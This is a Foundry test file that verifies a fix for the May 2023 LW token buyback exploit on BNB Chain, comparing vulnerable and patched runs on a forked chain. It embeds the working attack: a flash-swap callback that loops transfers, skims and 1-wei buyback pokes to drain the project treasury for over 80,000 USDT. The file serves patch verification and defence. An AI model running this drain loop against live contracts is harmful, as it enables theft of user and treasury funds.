// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the LW (GGGTOKEN) spot-price buyback, May 2023.
//
// The fix (patch/fix.diff): getTokenPrice() reads the LW/USDT pair's reserves and
// reverts if they were synced in this block; _transfer reads that price before the
// token's own fee swap; receive() spends the 3,000 USDT treasury buyback only for
// the owner. The runtime in patch/runtime/<address>.hex is built by
// crypto-training's scripts/build-poc-patch.mjs and is the code the Playground runs.
//
// Run: _shared/run_poc.sh 2023-05-LW_exp --match-path test/LW_patch.sol -vv

interface ILW is IERC20 {
    function getTokenPrice() external view returns (uint256);
    function thanPrice() external view returns (uint256);
    function owner() external view returns (address);
}

contract LWPatchTest is Test {
    ILW LW = ILW(payable(0x7B8C378df8650373d82CeB1085a18FE34031784F));
    IERC20 USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    Uni_Pair_V2 Pair = Uni_Pair_V2(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
    Uni_Pair_V2 LP = Uni_Pair_V2(0x6D2D124acFe01c2D2aDb438E37561a0269C6eaBB);
    Uni_Router_V2 Router = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    address marketAddr = 0xae2f168900D5bb38171B01c2323069E5FD6b57B9;

    string constant PATCHED_RUNTIME = "patch/runtime/0x7b8c378df8650373d82ceb1085a18fe34031784f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_133_285);
        vm.deal(address(this), 1 ether);
        vm.label(address(USDT), "USDT");
        vm.label(address(LW), "LW");
        vm.label(address(LP), "LP");
        vm.label(address(Pair), "Pair");
        vm.label(address(Router), "Router");
        vm.label(marketAddr, "marketAddr");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(LW), code);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        USDTToLW();
        while (USDT.balanceOf(marketAddr) > 3000 * 1e18) {
            LW.thanPrice();
            uint256 transferAmount = 2510e18 * 1e18 / LW.getTokenPrice();
            LW.transfer(address(LP), transferAmount);
            LW.thanPrice();
            LP.skim(address(this));
            payable(address(LW)).call{value: 1}("");
        }
        LWToUSDT();
        USDT.transfer(address(Pair), 1_002_507 * 1e18);
    }

    function USDTToLW() internal {
        USDT.approve(address(Router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(LW);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            USDT.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    function LWToUSDT() internal {
        LW.approve(address(Router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(LW);
        path[1] = address(USDT);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            LW.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    /// Control: the unpatched token pays the attacker out of the treasury.
    function test_vulnerable_exploitDrainsTreasury() public {
        uint256 treasuryBefore = USDT.balanceOf(marketAddr);
        (uint112 r0, uint112 r1,) = LP.getReserves();
        emit log_named_decimal_uint("vulnerable: treasury before", treasuryBefore, 18);

        Pair.swap(1_000_000 * 1e18, 0, address(this), new bytes(1));

        uint256 profit = USDT.balanceOf(address(this));
        uint256 treasuryAfter = USDT.balanceOf(marketAddr);
        emit log_named_decimal_uint("vulnerable: attacker USDT", profit, 18);
        emit log_named_decimal_uint("vulnerable: treasury after", treasuryAfter, 18);
        assertGt(profit, 80_000 ether, "vulnerable run should profit");
        // The loop stops once the treasury can no longer fund a 3,000 USDT buyback.
        // The final LW sale then pays a fee slice back, so the balance is not zero.
        assertLt(treasuryAfter, 10_000 ether, "treasury should be mostly drained");
        assertLt(treasuryAfter, treasuryBefore, "treasury should fall");
        // The dump is rolled into the same tx; reserves must have moved.
        (uint112 r0After, uint112 r1After,) = LP.getReserves();
        assertTrue(r0After != r0 || r1After != r1, "pool should have moved");
    }

    /// The same attack reverts on the patched price read. Treasury and the pool stay put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 treasuryBefore = USDT.balanceOf(marketAddr);
        uint256 attackerBefore = USDT.balanceOf(address(this));
        (uint112 r0, uint112 r1,) = LP.getReserves();
        emit log_named_decimal_uint("patched: treasury before", treasuryBefore, 18);

        vm.expectRevert("price updated this block");
        Pair.swap(1_000_000 * 1e18, 0, address(this), new bytes(1));

        emit log_named_decimal_uint("patched: treasury after", USDT.balanceOf(marketAddr), 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(this)), 18);
        assertEq(USDT.balanceOf(marketAddr), treasuryBefore, "treasury moved");
        assertEq(USDT.balanceOf(address(this)), attackerBefore, "attacker gained USDT");
        (uint112 r0After, uint112 r1After,) = LP.getReserves();
        assertEq(uint256(r0After), uint256(r0), "USDT reserve changed");
        assertEq(uint256(r1After), uint256(r1), "LW reserve changed");
    }

    /// Quiet price matches reserves, a later-block sell still trades, and a poke cannot spend the treasury.
    function test_patched_sellWorksAndPokeDoesNotSpend() public {
        emit log_named_address("unpatched owner", LW.owner());
        _applyPatch();
        assertEq(LP.token0(), address(USDT), "USDT is token0");
        assertEq(LP.token1(), address(LW), "LW is token1");

        (uint112 r0, uint112 r1, uint32 ts) = LP.getReserves();
        assertTrue(ts != uint32(block.timestamp), "fork block should not already be synced");
        uint256 reservePrice = uint256(r0) * 1e18 / uint256(r1);
        uint256 quoted = LW.getTokenPrice();
        emit log_named_decimal_uint("patched: getTokenPrice", quoted, 18);
        assertEq(quoted, reservePrice, "quiet price should be reserve0/reserve1");
        assertGt(quoted, 0.01 ether, "price unexpectedly small");
        assertLt(quoted, 0.1 ether, "price unexpectedly large");

        address alice = makeAddr("alice");
        uint256 fund = 20_000 ether;
        vm.prank(address(Pair));
        USDT.transfer(alice, fund);
        assertEq(USDT.balanceOf(alice), fund, "alice was not funded");

        vm.startPrank(alice);
        USDT.approve(address(Router), type(uint256).max);
        address[] memory buyPath = new address[](2);
        buyPath[0] = address(USDT);
        buyPath[1] = address(LW);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            fund, 0, buyPath, alice, block.timestamp
        );
        uint256 lwBought = LW.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice LW bought", lwBought, 18);
        assertGt(lwBought, 1000 ether, "buy should yield LW");
        vm.stopPrank();

        // The buy synced the pair. The sell has to be in a later block so the
        // price read sees that completed swap instead of reverting.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 15);

        uint256 armed = LW.thanPrice();
        uint256 aliceUsdtBefore = USDT.balanceOf(alice);
        vm.startPrank(alice);
        LW.approve(address(Router), type(uint256).max);
        address[] memory sellPath = new address[](2);
        sellPath[0] = address(LW);
        sellPath[1] = address(USDT);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            LW.balanceOf(alice), 0, sellPath, alice, block.timestamp
        );
        vm.stopPrank();

        uint256 aliceUsdtAfter = USDT.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice USDT from sell", aliceUsdtAfter - aliceUsdtBefore, 18);
        emit log_named_uint("patched: thanPrice before sell", armed);
        emit log_named_uint("patched: thanPrice after sell", LW.thanPrice());
        assertGt(aliceUsdtAfter, aliceUsdtBefore, "sell should pay USDT");
        assertGt(LW.thanPrice(), armed, "a large sell should arm the buyback");

        // Ownership was renounced (owner() == address(0)), so the guard closes the
        // buyback for every caller. A 1-wei poke must not spend treasury.
        assertEq(LW.owner(), address(0), "owner should stay renounced");
        uint256 treasuryBefore = USDT.balanceOf(marketAddr);
        uint256 armedAfterSell = LW.thanPrice();
        address bob = makeAddr("bob");
        vm.deal(bob, 1 ether);
        vm.prank(bob);
        (bool bobOk,) = payable(address(LW)).call{value: 1}("");
        assertTrue(bobOk, "poke should return");
        assertEq(USDT.balanceOf(marketAddr), treasuryBefore, "poke spent treasury");
        assertEq(LW.thanPrice(), armedAfterSell, "poke should not clear thanPrice");
        emit log_named_decimal_uint("patched: treasury after poke", USDT.balanceOf(marketAddr), 18);
    }
}
